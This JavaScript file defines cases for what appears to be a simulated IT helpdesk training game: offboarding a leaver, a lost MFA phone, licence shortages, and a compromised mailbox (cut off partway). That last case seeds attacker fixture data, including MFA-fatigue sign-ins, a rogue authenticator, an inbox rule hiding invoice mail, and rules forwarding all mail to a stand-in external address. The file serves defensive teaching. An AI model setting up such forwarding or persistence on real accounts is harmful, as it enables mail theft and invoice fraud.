// Ops Knight cases, third batch: brings every track to ten cases and rebuilds the levels as eight
// levels of five. IT: leavers, lost phones, licences, a compromised mailbox. Sysadmin: SSH keys,
// cron's PATH, inodes. Security: an open Redis, a web shell, a rogue root account. Network:
// /etc/hosts, NTP, a switch port VLAN, MTU over a VPN, ISP failover.
(() => {
const { R, pad, join, lines, M, G, CMDS, inCidr } = OpsTerm;
const { desk, psArgs, staff, person, groups, fmtList, fmtTable, psErr, sam, truthy } = OpsDesk;
const { addNginx, two } = OpsCases.helpers;
const isNull = v => v === undefined || v === true || /^\$?null$/i.test(String(v)) || v === '';
const needRoot = (c, msg) => c.user === 'root' ? null : R('', `${msg}: Permission denied (try sudo)`, 1);

// Microsoft Graph–style sign-in method cmdlets, shared by the IT cases.
const METHOD = { authenticator: 'Microsoft Authenticator', phone: 'Phone (SMS)', password: 'Password', hello: 'Windows Hello for Business', tap: 'Temporary Access Pass' };
function mg(m, guard) {
  m.mfa = m.mfa || {};
  const who = (named, pos) => sam(named.userid || named.identity || pos[0] || '');
  const missing = (cmd, s) => m.ad.users[s] ? null : psErr(cmd, `[Request_ResourceNotFound] : Resource '${s}' does not exist or one of its queried reference-property objects are not present.`);
  m.reg('Get-MgUserAuthenticationMethod', 'sign-in methods: Get-MgUserAuthenticationMethod -UserId jdoe', (c, a) => {
    const { named, pos } = psArgs(a); const s = who(named, pos); const e = missing('Get-MgUserAuthenticationMethod', s); if (e) return e;
    return R(fmtTable((m.mfa[s] || []).map(x => ({ Id: x.id, Method: METHOD[x.type], Detail: x.detail, Created: x.created })), ['Id', 'Method', 'Detail', 'Created']));
  });
  const remove = cmd => (c, a) => {
    const { named, pos } = psArgs(a); const s = who(named, pos); const e = missing(cmd, s) || guard?.(cmd, s); if (e) return e;
    const key = Object.keys(named).find(k => k !== 'userid' && /id$/.test(k)); const id = String(key ? named[key] : pos[1] || '').toLowerCase();
    if (id.length < 8) return psErr(cmd, 'Supply -MethodId: the Id column from Get-MgUserAuthenticationMethod (the first 8 characters are enough in this lab).');
    const hit = (m.mfa[s] || []).find(x => x.id.startsWith(id));
    if (!hit) return psErr(cmd, `[NotFound] : No authentication method with id '${id}' for ${s}.`);
    if (hit.type === 'password') return psErr(cmd, '[BadRequest] : The password method cannot be removed. Reset the password instead.');
    m.mfa[s] = m.mfa[s].filter(x => x !== hit); return R();
  };
  for (const n of ['Remove-MgUserAuthenticationMethod', 'Remove-MgUserAuthenticationMicrosoftAuthenticatorMethod', 'Remove-MgUserAuthenticationPhoneMethod']) m.cmds[n.toLowerCase()] = remove(n);
  m.cmdHelp.push(['Remove-MgUserAuthenticationMethod', 'remove one method: -UserId jdoe -MethodId ID']);
  m.reg('Revoke-MgUserSignInSession', 'sign a user out everywhere: Revoke-MgUserSignInSession -UserId jdoe', (c, a) => {
    const { named, pos } = psArgs(a); const s = who(named, pos); const e = missing('Revoke-MgUserSignInSession', s) || guard?.('Revoke-MgUserSignInSession', s); if (e) return e;
    m.flags.revoked = { ...(m.flags.revoked || {}), [s]: m.minute }; m.onRevoke?.(s);
    return R('\nValue\n-----\nTrue\n');
  });
}

const CASES3 = [
// ═══════════════════════════════════════ IT SUPPORT
{
  id: 'it-offboard', track: 'it', no: 'HD-1025', sev: 'P3', level: 'Beginner', minutes: 15,
  title: 'Marco leaves today', host: 'HELPDESK-01', from: 'HR · leaver form HR-4561',
  summary: 'Offboard a salesperson without losing his mail or his customers’ history.',
  ticket: ['HR leaver form: <b>Marco Torres</b> (mtorres, Sales) leaves today at 17:00. His manager <b>Taylor Brooks</b> (tbrooks) needs to keep reading his mailbox so no customer email is missed.', 'Company policy: disable leavers, remove their access, keep the account for 30 days, turn the mailbox into a shared mailbox and give the licence back.'],
  setup(m) {
    desk(m); staff(m);
    const everyone = Object.keys(m.ad.users);
    groups(m, [['Sales-All', 'Sales department', ['mtorres', 'tbrooks', 'dkim']], ['Sales-Drive-RW', 'Write access to \\\\files01\\Sales', ['mtorres', 'tbrooks', 'dkim']], ['CRM-Users', 'CRM single sign-on', ['mtorres', 'tbrooks', 'dkim', 'pshah']], ['M365-BusinessStandard', 'Assigns the Microsoft 365 Business Standard licence', everyone]]);
    m.ad.groups['VPN-Users'].members.add('mtorres');
    Object.assign(m.ad.users.mtorres, { title: 'Account Executive', manager: 'tbrooks', mobile: '+1 555 0177' });
    m.ad.users.tbrooks.title = 'Sales Manager';
    m.mbx = { mtorres: { type: 'UserMailbox', size: '38.2 GB (41,019,772,928 bytes)', items: 48211, perms: [], state: 'Licensed' } };
    const box = () => m.mbx.mtorres;
    m.onTick = mm => { const lic = mm.ad.groups['M365-BusinessStandard'].members.has('mtorres'); if (box().type === 'UserMailbox' && box().state !== 'Deleted') box().state = lic ? 'Licensed' : 'Disconnected'; if (box().type === 'SharedMailbox') box().state = lic ? 'Licensed (not needed for a shared mailbox)' : 'Shared, no licence needed'; };
    m.reg('Remove-ADPrincipalGroupMembership', 'Remove-ADPrincipalGroupMembership jdoe -MemberOf GroupA,GroupB', (c, a) => {
      const { named, pos } = psArgs(a); const u = m.userOf(named.identity || pos[0] || ''); if (!u) return psErr('Remove-ADPrincipalGroupMembership', `Cannot find an object with identity: '${pos[0] || ''}'.`);
      for (const g0 of String(named.memberof || '').split(',').map(s => s.trim()).filter(Boolean)) {
        const g = Object.keys(m.ad.groups).find(k => k.toLowerCase() === g0.toLowerCase()); if (!g) return psErr('Remove-ADPrincipalGroupMembership', `Cannot find an object with identity: '${g0}'.`);
        if (g === 'Domain Users') return psErr('Remove-ADPrincipalGroupMembership', 'The user cannot be removed from a group because the group is currently the user\'s primary group.');
        m.ad.groups[g].members.delete(u.sam);
      }
      return R();
    });
    m.reg('Remove-ADUser', 'delete an account: Remove-ADUser jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const u = m.userOf(named.identity || pos[0] || ''); if (!u) return psErr('Remove-ADUser', `Cannot find an object with identity: '${pos[0] || ''}'.`);
      if (!('confirm' in named) || truthy(named.confirm)) return R(`\nConfirm\nAre you sure you want to perform this action?\nPerforming the operation "Remove" on target "CN=${u.name},OU=${u.ou},OU=Staff,DC=corp,DC=example".\n(lab: there is no prompt here; add -Confirm:$false to go ahead)\n`);
      delete m.ad.users[u.sam]; for (const g of Object.values(m.ad.groups)) g.members.delete(u.sam);
      if (m.mbx[u.sam]) m.mbx[u.sam].state = 'Deleted'; m.flags.deleted = true; return R();
    });
    m.reg('Get-Mailbox', 'mailbox details: Get-Mailbox jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); const b = m.mbx[s];
      if (!b || b.state === 'Deleted') return psErr('Get-Mailbox', `The operation couldn't be performed because object '${s}' couldn't be found on 'EXCH01'.`);
      return R(fmtList([{ Name: m.ad.users[s]?.name || s, Alias: s, RecipientTypeDetails: b.type, PrimarySmtpAddress: `${s}@corp.example`, TotalItemSize: b.size, ItemCount: b.items, LicenseState: b.state, Note: 'Shared mailboxes up to 50 GB need no licence. A user mailbox without a licence is disconnected and deleted after 30 days.' }]));
    });
    m.reg('Set-Mailbox', 'convert: Set-Mailbox jdoe -Type Shared', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); const b = m.mbx[s];
      if (!b || b.state === 'Deleted') return psErr('Set-Mailbox', `The operation couldn't be performed because object '${s}' couldn't be found.`);
      if (!named.type) return psErr('Set-Mailbox', 'This lab supports -Type Shared or -Type Regular.');
      if (b.state === 'Disconnected') return psErr('Set-Mailbox', `The mailbox for ${s} is disconnected: it lost its licence while it was still a user mailbox, so Exchange will delete it in 30 days. Add the licence back, convert it, then remove the licence.`);
      b.type = /^shared$/i.test(named.type) ? 'SharedMailbox' : 'UserMailbox'; return R();
    });
    m.reg('Add-MailboxPermission', 'Add-MailboxPermission -Identity jdoe -User boss -AccessRights FullAccess', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); const b = m.mbx[s]; const u = m.userOf(named.user || '');
      if (!b || b.state === 'Deleted') return psErr('Add-MailboxPermission', `The operation couldn't be performed because object '${s}' couldn't be found.`);
      if (!u) return psErr('Add-MailboxPermission', `The user "${named.user || ''}" couldn't be found. Use -User.`);
      if (!/^fullaccess$/i.test(String(named.accessrights || ''))) return psErr('Add-MailboxPermission', 'Use -AccessRights FullAccess.');
      if (!b.perms.includes(u.sam)) b.perms.push(u.sam);
      return R(fmtTable([{ Identity: m.ad.users[s]?.name || s, User: `CORP\\${u.sam}`, AccessRights: '{FullAccess}', IsInherited: 'False', Deny: 'False' }], ['Identity', 'User', 'AccessRights', 'IsInherited', 'Deny']));
    });
    m.reg('Get-MailboxPermission', 'who can open a mailbox: Get-MailboxPermission jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); const b = m.mbx[s]; if (!b) return psErr('Get-MailboxPermission', `'${s}' couldn't be found.`);
      return R(fmtTable([{ User: 'NT AUTHORITY\\SELF', AccessRights: '{FullAccess, ReadPermission}' }, ...b.perms.map(p => ({ User: `CORP\\${p}`, AccessRights: '{FullAccess}' }))], ['User', 'AccessRights']));
    });
  },
  questions: [{ text: 'Which group gave Marco his Microsoft 365 licence?', answers: ['m365-businessstandard', 'm365 business standard'] }],
  objectives: [
    { text: 'Marco can no longer sign in, but his account still exists', check: m => m.ad.users.mtorres && !m.ad.users.mtorres.enabled },
    { text: 'He is in no group except Domain Users', check: m => m.ad.users.mtorres && m.memberOf('mtorres').join() === 'Domain Users' },
    { text: 'His mailbox is shared, and Taylor Brooks has Full Access to it', check: m => m.mbx.mtorres.type === 'SharedMailbox' && m.mbx.mtorres.perms.includes('tbrooks') },
    { text: 'His licence is free again and none of his mail was lost', check: m => m.ad.users.mtorres && !m.ad.groups['M365-BusinessStandard'].members.has('mtorres') && m.mbx.mtorres.type === 'SharedMailbox' && !m.flags.deleted },
  ],
  hints: [
    'Look before you change: <code>Get-ADUser mtorres -Properties *</code> and <code>Get-ADPrincipalGroupMembership mtorres</code>. One group’s description mentions a licence.',
    '<code>Disable-ADAccount mtorres</code> stops sign-ins. Don’t use <code>Remove-ADUser</code>: policy keeps leavers for 30 days so mail, files and audit history stay attached to a real account.',
    'Order matters: convert the mailbox first (<code>Set-Mailbox mtorres -Type Shared</code>), then give Taylor access (<code>Add-MailboxPermission -Identity mtorres -User tbrooks -AccessRights FullAccess</code>). Removing the licence from a user mailbox disconnects it.',
    'Then remove the groups: <code>Remove-ADPrincipalGroupMembership mtorres -MemberOf Sales-All,Sales-Drive-RW,CRM-Users,VPN-Users,M365-BusinessStandard</code>. Domain Users stays: it is his primary group.',
  ],
  learned: [
    '<b>Disable, don’t delete.</b> A deleted account takes its mailbox, OneDrive and audit trail with it. Disable on the last day; delete after the retention period.',
    '<b>Shared mailboxes are free</b> (up to 50 GB) and need no password: the manager opens them with their own account, so nobody needs Marco’s password.',
    '<b>Convert before you unlicense.</b> A user mailbox without a licence is disconnected and deleted after 30 days.',
    '<b>Groups are access.</b> Removing a leaver from groups closes file shares, VPN and SaaS apps that use single sign-on in one place. Keep a checklist so nothing is missed.',
  ],
},
{
  id: 'it-mfa', track: 'it', no: 'HD-1028', sev: 'P2', level: 'Intermediate', minutes: 20,
  title: 'Lost phone on holiday', host: 'HELPDESK-01', from: 'Kim Chen · Finance · hotel phone',
  summary: 'Kim lost the phone her sign-in codes go to and has a deadline today.',
  ticket: ['A caller says she is <b>Kim Chen</b> (kchen, Finance), on holiday in Lisbon. Her phone was stolen yesterday, so she can’t approve sign-in prompts, and she has to send the month-end report today. She is calling from the hotel’s phone.', 'Get her signed in safely. Policy HD-SEC-04: confirm a caller’s identity before changing anything about how they sign in.'],
  setup(m) {
    desk(m); staff(m);
    Object.assign(m.ad.users.kchen, { title: 'Financial Analyst', manager: 'rhughes', mobile: '+1 555 0142' });
    m.ad.users.rhughes.title = 'Head of Finance';
    m.mfa = { kchen: [
      { id: '28c10230-6103-485e-b985-444c60001490', type: 'password', detail: 'last changed 2026-10-02', created: '2023-04-17' },
      { id: 'a3f1c9e2-7b44-4d0e-9c1a-2f5e8b7d6c31', type: 'authenticator', detail: 'iPhone 13 (Kim’s iPhone)', created: '2024-01-09' },
      { id: '3179e48a-750b-4051-897c-87b9720928f7', type: 'phone', detail: '+1 555 0142 (mobile)', created: '2024-01-09' },
      { id: 'e9b2d4f0-1c3a-4b5d-8e7f-0a1b2c3d4e5f', type: 'hello', detail: 'LT-0388 (her work laptop)', created: '2025-06-30' },
    ] };
    mg(m, (cmd, s) => !m.flags.verified && s === 'kchen' ? psErr(cmd, 'Blocked by helpdesk policy HD-SEC-04: record an identity check for kchen first (Invoke-CallBack or Request-ManagerVerification).') : null);
    m.reg('Invoke-CallBack', 'call the number on file: Invoke-CallBack jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const u = m.userOf(named.identity || pos[0] || ''); if (!u) return psErr('Invoke-CallBack', 'User not found.');
      m.flags.calledBack = true;
      return R(`Calling ${u.mobile || '(no number on file)'} (mobile on file for ${u.name})…\nNo answer. The call goes straight to voicemail.\n\nThe only number on file is the phone that was stolen, so a callback cannot prove who is calling.\n`);
    });
    m.reg('Request-ManagerVerification', 'ask the manager to confirm a caller: Request-ManagerVerification jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const u = m.userOf(named.identity || pos[0] || ''); if (!u) return psErr('Request-ManagerVerification', 'User not found.');
      if (u.sam !== 'kchen') return R(`${u.name} is not the caller on this ticket.\n`);
      m.flags.verified = true;
      return R(`Teams message sent to Robin Hughes (Head of Finance, Kim’s manager):\n  “Helpdesk: is Kim Chen calling us from a hotel in Lisbon? Please confirm on a video call.”\n\n08:52  Robin Hughes: Yes. I’m on a video call with her now, it’s Kim. Her phone was stolen at the airport.\n\nVerification recorded on the ticket: VER-5521 (manager, video).\n`);
    });
    m.reg('New-MgUserAuthenticationTemporaryAccessPassMethod', 'one-time sign-in pass: -UserId jdoe -LifetimeInMinutes 60 -IsUsableOnce', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.userid || pos[0] || ''); if (!m.ad.users[s]) return psErr('New-MgUserAuthenticationTemporaryAccessPassMethod', `Resource '${s}' does not exist.`);
      if (!m.flags.verified) return psErr('New-MgUserAuthenticationTemporaryAccessPassMethod', 'Blocked by helpdesk policy HD-SEC-04: record an identity check first.');
      const life = named.lifetimeinminutes === undefined ? 60 : +named.lifetimeinminutes; const once = 'isusableonce' in named && truthy(named.isusableonce);
      if (!(life >= 10 && life <= 1440)) return psErr('New-MgUserAuthenticationTemporaryAccessPassMethod', 'LifetimeInMinutes must be between 10 and 1440 (tenant policy).');
      m.flags.tap = { life, once };
      m.mfa[s] = (m.mfa[s] || []).filter(x => x.type !== 'tap').concat({ id: 'f1e2d3c4-b5a6-4978-8a9b-0c1d2e3f4a5b', type: 'tap', detail: `${life} min${once ? ', one use' : ', reusable'}`, created: '2026-11-30' });
      return R(fmtList([{ Id: 'f1e2d3c4-b5a6-4978-8a9b-0c1d2e3f4a5b', CreatedDateTime: '30/11/2026 08:55:12', IsUsable: 'True', IsUsableOnce: once ? 'True' : 'False', LifetimeInMinutes: life, MethodUsabilityReason: 'EnabledByPolicy', TemporaryAccessPass: 'Lq7#mR4k-Wz2v' }]) + '\nRead the pass to her over the phone. She signs in with it and registers a new phone.\n');
    });
  },
  questions: [{ text: 'Who confirmed the caller really is Kim?', answers: ['robin hughes', 'rhughes', 'robin', 'her manager', 'manager'], before: m => !m.flags.verified && 'Nobody has confirmed it yet.' }],
  objectives: [
    { text: 'Her identity was confirmed by her manager, not by the stolen phone', check: m => !!m.flags.verified },
    { text: 'The stolen phone’s Authenticator and SMS methods are removed', check: m => !m.mfa.kchen.some(x => x.type === 'authenticator' || x.type === 'phone') },
    { text: 'Her laptop’s Windows Hello was left alone', check: m => m.mfa.kchen.some(x => x.type === 'hello') },
    { text: 'She has a one-time Temporary Access Pass valid for 8 hours or less', check: m => m.flags.tap?.once && m.flags.tap.life <= 480 },
    { text: 'Sessions on the stolen phone are signed out', check: m => m.flags.revoked?.kchen != null },
  ],
  hints: [
    'Anyone can say they are Kim. Try the number on file first: <code>Invoke-CallBack kchen</code>. Why can’t that work today?',
    'Ask someone who knows her: <code>Get-ADUser kchen -Properties Manager</code>, then <code>Request-ManagerVerification kchen</code>.',
    'See how she signs in: <code>Get-MgUserAuthenticationMethod -UserId kchen</code>. Remove the two methods that live on the stolen phone, e.g. <code>Remove-MgUserAuthenticationMethod -UserId kchen -MethodId a3f1c9e2</code>. Keep the laptop.',
    '<code>Revoke-MgUserSignInSession -UserId kchen</code> signs the stolen phone out of mail and Teams. Then <code>New-MgUserAuthenticationTemporaryAccessPassMethod -UserId kchen -LifetimeInMinutes 60 -IsUsableOnce</code>.',
  ],
  learned: [
    '<b>Verify through a channel the attacker doesn’t control.</b> A callback to the number on file proves nothing when that phone is the thing that was stolen. A manager on video does.',
    '<b>Remove what was lost, keep what wasn’t.</b> The Authenticator and SMS number lived on the phone; the laptop’s Windows Hello is still hers.',
    '<b>A Temporary Access Pass beats a password reset.</b> It is short-lived, single-use, and lets her register her new phone herself. Her password was never the problem.',
    '<b>Revoke sessions.</b> A stolen phone may still be signed in to mail. Revoking forces every device to sign in again.',
  ],
},
{
  id: 'it-licence', track: 'it', no: 'HD-1031', sev: 'P3', level: 'Intermediate', minutes: 15,
  title: 'The new hire has no Outlook', host: 'HELPDESK-01', from: 'Taylor Brooks · Sales manager',
  summary: 'Sam started today; Outlook says the account has no licence.',
  ticket: ['“Sam Rivera started in Sales today. Outlook and Teams both say there is no licence for this account. Can you sort it before our 11:00 meeting?” — Taylor Brooks', 'Finance has frozen spending until January, so buying more licences is not an option.'],
  setup(m) {
    desk(m); staff(m);
    const leavers = [['jlee', 'Jamie Lee', 'Sales', 'Left 2026-08-15 (HR-4471)', '2026-08-14 17:02'], ['bnovak', 'Bo Novak', 'Finance', 'Left 2026-09-30 (HR-4502)', '2026-09-30 16:40'], ['ewright', 'Eli Wright', 'Engineering', 'Left 2026-10-31 (HR-4533)', '2026-10-31 15:12'], ['lpatel', 'Lena Patel', 'Marketing', 'Parental leave until 2027-03-01: keep her mailbox and licence (HR-4519)', '2026-10-17 12:30']];
    for (const [s, n, ou, desc, last] of leavers) m.ad.users[s] = person(s, n, ou, { enabled: false, desc, lastLogon: last });
    m.ad.users.srivera = person('srivera', 'Sam Rivera', 'Sales', { title: 'Sales Associate', manager: 'tbrooks', lastLogon: '2026-11-30 08:31', pwdLastSet: '2026-11-30 08:31' });
    const all = Object.keys(m.ad.users);
    m.ad.groups['Domain Users'].members = new Set(all);
    groups(m, [['M365-BusinessStandard', 'Assigns the Microsoft 365 Business Standard licence', all]]);
    m.lic = { total: 13, has: new Set(all.filter(s => s !== 'srivera')), err: { srivera: 'CountViolation' } };
    const grp = () => m.ad.groups['M365-BusinessStandard'].members;
    const sweep = mm => {
      for (const s of [...mm.lic.has]) if (!grp().has(s) || !mm.ad.users[s]) mm.lic.has.delete(s);
      for (const s of grp()) if (!mm.lic.has.has(s) && !mm.lic.err[s]) { if (mm.lic.has.size < mm.lic.total) mm.lic.has.add(s); else mm.lic.err[s] = 'CountViolation'; }
      for (const s of Object.keys(mm.lic.err)) if (!grp().has(s)) delete mm.lic.err[s];
    };
    m.onTick = sweep;
    m.reg('Get-MgSubscribedSku', 'licences the company owns: Get-MgSubscribedSku', () => R(fmtTable([{ SkuPartNumber: 'O365_BUSINESS_PREMIUM', Product: 'Microsoft 365 Business Standard', PrepaidUnits: m.lic.total, ConsumedUnits: m.lic.has.size, Available: m.lic.total - m.lic.has.size }], ['SkuPartNumber', 'Product', 'PrepaidUnits', 'ConsumedUnits', 'Available'])));
    m.reg('Get-MgUserLicenseDetail', 'a user\'s licences: Get-MgUserLicenseDetail -UserId jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.userid || pos[0] || ''); if (!m.ad.users[s]) return psErr('Get-MgUserLicenseDetail', `Resource '${s}' does not exist.`);
      if (m.lic.has.has(s)) return R(fmtTable([{ SkuPartNumber: 'O365_BUSINESS_PREMIUM', AssignedByGroup: 'M365-BusinessStandard', State: 'Active', ServicePlans: 'EXCHANGE_S_STANDARD, TEAMS1, SHAREPOINTSTANDARD, OFFICE_BUSINESS' }], ['SkuPartNumber', 'AssignedByGroup', 'State', 'ServicePlans']));
      if (m.lic.err[s]) return R(`No licences assigned.\n\nLicence assignment states:\n  SkuPartNumber   : O365_BUSINESS_PREMIUM\n  AssignedByGroup : M365-BusinessStandard\n  State           : Error\n  Error           : ${m.lic.err[s]} (there were no licences left to assign)\n\nAfter freeing licences, reprocess: Invoke-MgReprocessUserLicenseAssignment -UserId ${s}\n`);
      return R('No licences assigned.\n');
    });
    m.reg('Invoke-MgReprocessUserLicenseAssignment', 'retry group licensing: Invoke-MgReprocessUserLicenseAssignment -UserId jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.userid || pos[0] || ''); if (!m.ad.users[s]) return psErr('Invoke-MgReprocessUserLicenseAssignment', `Resource '${s}' does not exist.`);
      delete m.lic.err[s]; sweep(m);
      return R(fmtList([{ Id: `${s}@corp.example`, DisplayName: m.ad.users[s].name, LicenseState: m.lic.has.has(s) ? 'Active' : 'Error: CountViolation' }]));
    });
  },
  questions: [
    { text: 'How many Business Standard licences does the company own?', answers: ['13', 'thirteen'] },
    { text: 'Which disabled account must keep its licence?', answers: ['lpatel', 'lena patel', 'lena'] },
  ],
  objectives: [
    { text: 'Sam Rivera has a working Microsoft 365 licence', check: m => m.lic.has.has('srivera') },
    { text: 'People who have left no longer hold licences', check: m => ['jlee', 'bnovak', 'ewright'].every(s => !m.lic.has.has(s)) },
    { text: 'Lena Patel, on parental leave, still has hers', check: m => m.lic.has.has('lpatel') },
    { text: 'No current staff member lost a licence', check: m => ['pshah', 'mtorres', 'asmith', 'dortiz', 'tbrooks', 'kchen', 'jmorales', 'rhughes', 'dkim'].every(s => m.lic.has.has(s)) },
  ],
  hints: [
    'Ask why: <code>Get-MgUserLicenseDetail -UserId srivera</code>, then <code>Get-MgSubscribedSku</code> to see how many you own and how many are used.',
    'Licences come from group membership: <code>Get-ADGroupMember M365-BusinessStandard</code>. Who in that list no longer works here? <code>Search-ADAccount -AccountDisabled</code> shows disabled accounts and why.',
    'Read every description before you remove anyone. Then <code>Remove-ADGroupMember M365-BusinessStandard -Members jlee,bnovak,ewright</code>.',
    'Group licensing doesn’t retry by itself after an error: <code>Invoke-MgReprocessUserLicenseAssignment -UserId srivera</code>, then check with <code>Get-MgUserLicenseDetail -UserId srivera</code>.',
  ],
  learned: [
    '<b>Leavers keep licences until someone removes them.</b> Three disabled accounts were holding licences the company was paying for every month.',
    '<b>Disabled doesn’t always mean gone.</b> Parental leave, sabbaticals and long sick leave look the same in a list. Read the description, or ask HR, before removing access.',
    '<b>Group-based licensing</b> makes joiners and leavers a group change, but a failed assignment stays failed until you reprocess it.',
    '<b>Make it routine.</b> A monthly report of disabled accounts that still hold licences would have prevented this ticket.',
  ],
},
{
  id: 'it-compromised', track: 'it', no: 'HD-1034', sev: 'P1', level: 'Advanced', minutes: 25,
  title: 'Customers got a fake invoice from Dana', host: 'HELPDESK-01', from: 'Dana Ortiz · Marketing · phone',
  summary: 'Customers received payment requests from Dana’s mailbox that she never sent.',
  ticket: ['“Three customers called about an invoice I sent this morning with new bank details. I didn’t send anything! I did approve a sign-in prompt on my phone at about six, I thought it was Outlook updating.” — Dana Ortiz', 'Get the attacker out of Dana’s account and make sure they can’t get back in, without locking Dana out of her work for the day.'],
  setup(m) {
    desk(m); staff(m);
    Object.assign(m.ad.users.dortiz, { title: 'Marketing Manager', mobile: '+1 555 0163' });
    m.mfa = { dortiz: [
      { id: '28c10230-6103-485e-b985-444c60001490', type: 'password', detail: 'last changed 2026-09-14', created: '2022-02-01' },
      { id: '6d2a8f14-93b7-4c1e-a5d0-7e8f9a0b1c2d', type: 'authenticator', detail: 'iPhone 14 (Dana’s iPhone)', created: '2025-02-11' },
      { id: 'c47e1b90-2a5f-4d38-9e61-b8a7f6e5d4c3', type: 'authenticator', detail: 'SM-G991B', created: '2026-11-30 06:14', attacker: true },
    ] };
    mg(m);
    const ATK = '203.0.113.199', FWD = 'dana-ortiz-invoices@mailbox-secure.example';
    m.atk = { session: true };
    m.signins = [
      ['2026-11-29 17:31', '10.0.10.44', 'London, GB', 'Outlook', 'Success', 'MFA: Authenticator on iPhone 14'],
      ['2026-11-30 06:11', ATK, 'Amsterdam, NL', 'OfficeHome', 'Failure', 'MFA denied by user'],
      ['2026-11-30 06:12', ATK, 'Amsterdam, NL', 'OfficeHome', 'Success', 'MFA: push approved on iPhone 14'],
      ['2026-11-30 06:14', ATK, 'Amsterdam, NL', 'My Sign-Ins', 'Success', 'Registered new Authenticator: SM-G991B'],
      ['2026-11-30 06:20', ATK, 'Amsterdam, NL', 'Exchange Online', 'Success', 'MFA satisfied by token'],
      ['2026-11-30 08:02', '10.0.10.44', 'London, GB', 'Outlook', 'Success', 'MFA: Authenticator on iPhone 14'],
    ];
    m.mbx = { dortiz: { fwd: FWD, both: true } };
    m.rules = [
      { id: 1001, name: 'Newsletters', enabled: true, desc: "If the message:\n  is from newsletter@industryweekly.example\nTake the following actions:\n  Move the message to folder 'Newsletters'" },
      { id: 1002, name: '.', enabled: true, attacker: true, desc: "If the message:\n  includes 'invoice' or 'payment' or 'bank' in the subject or body\nTake the following actions:\n  Move the message to folder 'RSS Subscriptions'\n  and mark the message as read" },
      { id: 1003, name: '..', enabled: true, attacker: true, fwd: true, desc: `If the message:\n  (applies to all messages)\nTake the following actions:\n  Forward the message to '${FWD}'` },
    ];
    let next = 1004;
    m.onRevoke = s => { if (s === 'dortiz') m.atk.session = false; };
    m.onTick = mm => {
      const u = mm.ad.users.dortiz, hasKey = mm.mfa.dortiz.some(x => x.attacker), reset = !!mm.flags.reset?.dortiz;
      if (!u.enabled) mm.atk.session = false;
      else if (!mm.atk.session && !reset && hasKey) { mm.atk.session = true; mm.signins.push([`2026-11-30 09:${two(10 + mm.minute % 50)}`, ATK, 'Amsterdam, NL', 'Exchange Online', 'Success', 'MFA: Authenticator on SM-G991B (password still valid)']); }
      if (mm.atk.session) {
        const t = `2026-11-30 09:${two(10 + mm.minute % 50)}`;
        if (!mm.rules.some(r => r.fwd && r.enabled)) { mm.rules.push({ id: next++, name: '...', enabled: true, attacker: true, fwd: true, desc: `If the message:\n  (applies to all messages)\nTake the following actions:\n  Forward the message to '${FWD}'` }); mm.signins.push([t, ATK, 'Amsterdam, NL', 'Exchange Online', 'Success', 'New-InboxRule "..." (forward to external)']); }
        if (!mm.mbx.dortiz.fwd) { mm.mbx.dortiz.fwd = FWD; mm.signins.push([t, ATK, 'Amsterdam, NL', 'Exchange Online', 'Success', 'Set-Mailbox -ForwardingSmtpAddress']); }
      }
    };
    m.reg('Get-MgAuditLogSignIn', 'sign-in log: Get-MgAuditLogSignIn -UserId jdoe', (c, a) => {
      const { named, pos } = psArgs(a); const s = sam(named.userid || pos[0] || (String(named.filter || '').match(/'([^']+)'/) || [])[1] || '');
      if (s !== 'dortiz') return R(m.ad.users[s] ? 'No unusual sign-ins.\n' : '', m.ad.users[s] ? '' : 'Supply -UserId.');
      return R(fmtTable(m.signins.map(r => ({ Time: r[0], IPAddress: r[1], Location: r[2], App: r[3], Result: r[4], Detail: r[5] })), ['Time', 'IPAddress', 'Location', 'App', 'Result', 'Detail']));
    });
    m.reg('Get-InboxRule', 'mailbox rules: Get-InboxRule -Mailbox jdoe', (c, a) => {
      const { named, pos } = psArgs(a); if (sam(named.mailbox || pos[0]) !== 'dortiz') return R('');
      return R(fmtList(m.rules.map((r, i) => ({ Name: r.name, Enabled: r.enabled ? 'True' : 'False', Priority: i + 1, RuleIdentity: r.id, Description: r.desc }))));
    });
    const findRule = (named, pos) => { const id = String(named.identity ?? pos[1] ?? pos[0] ?? '').replace(/^.*\\/, ''); return m.rules.find(r => String(r.id) === id || r.name === id); };
    m.reg(['Remove-InboxRule', 'Disable-InboxRule'], 'Remove-InboxRule -Mailbox jdoe -Identity RULEID', () => R());
    m.cmds['remove-inboxrule'] = (c, a) => { const { named, pos } = psArgs(a); const r = findRule(named, pos); if (!r) return psErr('Remove-InboxRule', `The Inbox rule "${named.identity ?? ''}" couldn't be found. Use -Identity with the RuleIdentity number.`); m.rules = m.rules.filter(x => x !== r); return R(); };
    m.cmds['disable-inboxrule'] = (c, a) => { const { named, pos } = psArgs(a); const r = findRule(named, pos); if (!r) return psErr('Disable-InboxRule', `The Inbox rule "${named.identity ?? ''}" couldn't be found.`); r.enabled = false; return R(); };
    m.reg('Get-Mailbox', 'forwarding settings: Get-Mailbox jdoe', (c, a) => { const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); if (s !== 'dortiz') return psErr('Get-Mailbox', `'${s}' couldn't be found.`); return R(fmtList([{ Name: 'Dana Ortiz', RecipientTypeDetails: 'UserMailbox', PrimarySmtpAddress: 'dortiz@corp.example', ForwardingSmtpAddress: m.mbx.dortiz.fwd ? 'smtp:' + m.mbx.dortiz.fwd : '', DeliverToMailboxAndForward: m.mbx.dortiz.fwd ? 'True' : 'False' }])); });
    m.reg('Set-Mailbox', 'Set-Mailbox jdoe -ForwardingSmtpAddress $null', (c, a) => { const { named, pos } = psArgs(a); const s = sam(named.identity || pos[0]); if (s !== 'dortiz') return psErr('Set-Mailbox', `'${s}' couldn't be found.`); if ('forwardingsmtpaddress' in named) m.mbx.dortiz.fwd = isNull(named.forwardingsmtpaddress) ? null : String(named.forwardingsmtpaddress).replace(/^smtp:/i, ''); return R(); });
  },
  questions: [
    { text: 'From which IP address did the attacker sign in?', answers: ['203.0.113.199'] },
